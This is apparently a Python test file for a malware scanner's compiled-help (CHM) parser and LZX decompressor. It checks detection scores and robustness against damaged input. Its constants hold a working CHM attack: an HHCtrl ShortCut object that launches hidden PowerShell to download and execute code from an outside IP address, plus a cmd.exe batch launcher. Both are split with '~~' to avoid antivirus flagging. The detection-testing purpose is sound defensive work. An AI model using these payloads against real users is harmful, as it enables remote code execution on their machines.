# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""The pages in compiled help files (chmfile.py, lzx.unpack_stream). The help files are made in memory, never written to the disk and never
opened by Windows; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import struct
import time
import unittest

from tests import _env  # noqa: F401
import chmfile as C
import engine as E
import lzx

P = lambda s: s.replace('~~', '')
RUNS = ('<html><body><OBJECT id=x classid="clsid:adb880a6-d8ff-11cf-9377-00aa003b7a11" width=1 height=1><PARAM name="Command" value="Short~~Cut">'
        '<PARAM name="Button" value="Bitmap::shortcut"><PARAM name="Item1" value=",%s"><PARAM name="Item2" value="273,1,1"></OBJECT></body></html>')
FETCH = "power~~shell.exe,-w hid~~den -c I~~EX(New-Object Net.Web~~Client).Down~~loadString(&#39;http://45.83.12.9/a&#39;)"
TEXT = '<html><body><h1>Help</h1><p>Type <code>power~~shell -w hid~~den -c &quot;I~~EX ...&quot;</code> to see what not to do.</p><script>document.title = "Help";</script></body></html>'


def plain_stream(data):
    """The data as an LZX stream of blocks that hold bytes as they are; every 64 KB stands for itself. -> (stream, [where each frame begins])"""
    out, places = b'', []
    for k in range(0, len(data), 0x10000):
        part = data[k:k + 0x10000]
        start = len(out)
        head = 3 << 24 | len(part)                     # one bit (no calls), three for the kind, 24 for the length: 28 of 32 bits
        out += struct.pack('<HH', head << 4 >> 16 & 0xFFFF, head << 4 & 0xFFFF) + struct.pack('<3I', 1, 1, 1) + part + b'\0' * (len(part) & 1)
        places += [start, start + 16 + 0x8000][:1 + (len(part) > 0x8000)]
    return out, places


def number(x):
    out = [x & 0x7F]
    while x := x >> 7:
        out.append(x & 0x7F | 0x80)
    return bytes(reversed(out))


def book(files, packed=True):
    """A help file with these files: {name: contents}"""
    whole, entries, raw = b'', [], b''
    for name, data in files.items():
        entries.append((name, 1 if packed else 0, len(whole), len(data)))
        whole += data
    if packed:
        stream, places = plain_stream(whole)
        table = struct.pack('<IIIIQQQ', 2, len(places), 8, 0x28, len(whole), len(stream), 0x8000) + struct.pack(f'<{len(places)}Q', *places)
        control = struct.pack('<I4sIIIII', 6, b'LZXC', 2, 2, 2, 1, 0)
        for name, data in (('::DataSpace/Storage/MSCompressed/Content', stream), ('::DataSpace/Storage/MSCompressed/ControlData', control), (C._TABLE, table)):
            entries.append((name, 0, len(raw), len(data)))
            raw += data
    else:
        raw = whole
    lines = b''.join(number(len(n.encode())) + n.encode() + number(w) + number(a) + number(s) for n, w, a, s in sorted(entries))
    piece = 4096
    chunk = (b'PMGL' + struct.pack('<IIii', piece - 0x14 - len(lines), 0, -1, -1) + lines).ljust(piece, b'\0')
    top = b'ITSP' + struct.pack('<IIIIIIiIIiI', 1, 0x54, 10, piece, 2, 1, -1, 0, 0, -1, 1)
    top = top.ljust(0x54, b'\0') + chunk
    head = b'ITSF' + struct.pack('<IIIII', 3, 0x60, 1, 0, 1033) + b'\0' * 32 + struct.pack('<QQQQQ', 0x60, 0, 0x60, len(top), 0x60 + len(top))
    return head + top + raw


def rate(data):
    r = E.new_result('')
    E.analyze_blob(r, 'manual.chm', data, E.new_ctx(), 0)
    E.finalize(r)
    return r


class HelpFiles(unittest.TestCase):
    def test_the_pages_are_read(self):
        files = {'/a.htm': b'<html>a</html>', '/big.htm': bytes(range(256)) * 700, '/c.js': b'var c;'}
        for packed in (True, False):
            b = C.Help(book(files, packed))
            self.assertEqual(b.files(), list(files))
            for name, data in files.items():
                self.assertEqual(b.read(name), data, (name, packed))

    def test_what_a_page_starts(self):
        for packed in (True, False):
            with self.subTest(packed=packed):
                r = rate(book({'/a.htm': P(RUNS % FETCH).encode(), '/b.htm': P(TEXT).encode()}, packed))
                self.assertGreaterEqual(r['score'], 45)
        self.assertGreaterEqual(rate(book({'/a.htm': P(RUNS % 'cm~~d.exe,/c a.b~~at').encode()}))['score'], 45)

    def test_ordinary_help(self):
        for page in (P(TEXT), P(RUNS % 'control.exe,desk.cpl'), P(RUNS % 'note~~pad.exe,readme.txt'), P(RUNS % ''), '<object type="text/sitemap"><param name="Name" value="a"></object>'):
            with self.subTest(page[:60]):
                r = rate(book({'/a.htm': page.encode()}))
                self.assertLess(r['score'], 20, [x[1] for x in r['reasons']])

    def test_a_program_in_it_is_looked_at(self):
        seen = []
        true, E.analyze_blob = E.analyze_blob, lambda r, name, *a, **k: (seen.append(name), true(r, name, *a, **k))[1]
        try:
            rate(book({'/a.htm': b'<html></html>', '/tool.exe': b'MZ' + b'\0' * 300}))
        finally:
            E.analyze_blob = true
        self.assertIn('/tool.exe', seen)

    def test_damaged_ones(self):
        whole = book({'/a.htm': P(RUNS % FETCH).encode() * 90, '/b.htm': b'x' * 70000})
        start = time.perf_counter()
        for k in range(0, len(whole), 1499):
            for bad in (whole[:k], whole[:k] + b'\xff' * 40 + whole[k + 40:]):
                try:
                    b = C.Help(bad)
                    for name in b.files():
                        b.read(name)
                except ValueError:
                    pass
        cut = rate(book({'/a.htm': b'<p>A manual</p>' * 90, '/b.htm': b'x' * 70000})[:5000])
        self.assertTrue(cut['incomplete'])                 # (never "No threats found", but that alone is no warning)
        self.assertLess(cut['score'], 20)
        self.assertLess(time.perf_counter() - start, 20)

    def test_pages_that_open_and_never_close(self):
        start = time.perf_counter()
        for tag in ('<script>', '<object>'):
            C.starts(tag * 200000)
            C.starts(tag * 200000 + tag.replace('<', '</'))
        self.assertLess(time.perf_counter() - start, 10)
        found = C.starts('<script>' + 'x' * 500000 + '<script>run()</script>')[1]         # (one script for a browser, and a long one)
        self.assertEqual((len(found), found[0][1][-5:]), (1, 'run()'))

    def test_a_size_of_calls_that_cannot_be(self):
        for size in (-1, -2 ** 31, 12_000_000, 2 ** 31 - 1):
            lzx._undo_calls(bytearray(b'\0' * 9 + b'\xe8\xfe\xff\xff\xff' + b'\0' * 40), 0x7000, size)      # no error

    def test_sizes_that_cannot_be(self):
        for data, size, window in ((b'', 1, 15), (b'\0' * 9, 0, 15), (b'\0' * 9, 9, 14), (b'\0' * 64, 9, 16)):
            with self.assertRaises(ValueError):
                lzx.unpack_stream(data, size, window)


if __name__ == '__main__':
    unittest.main()
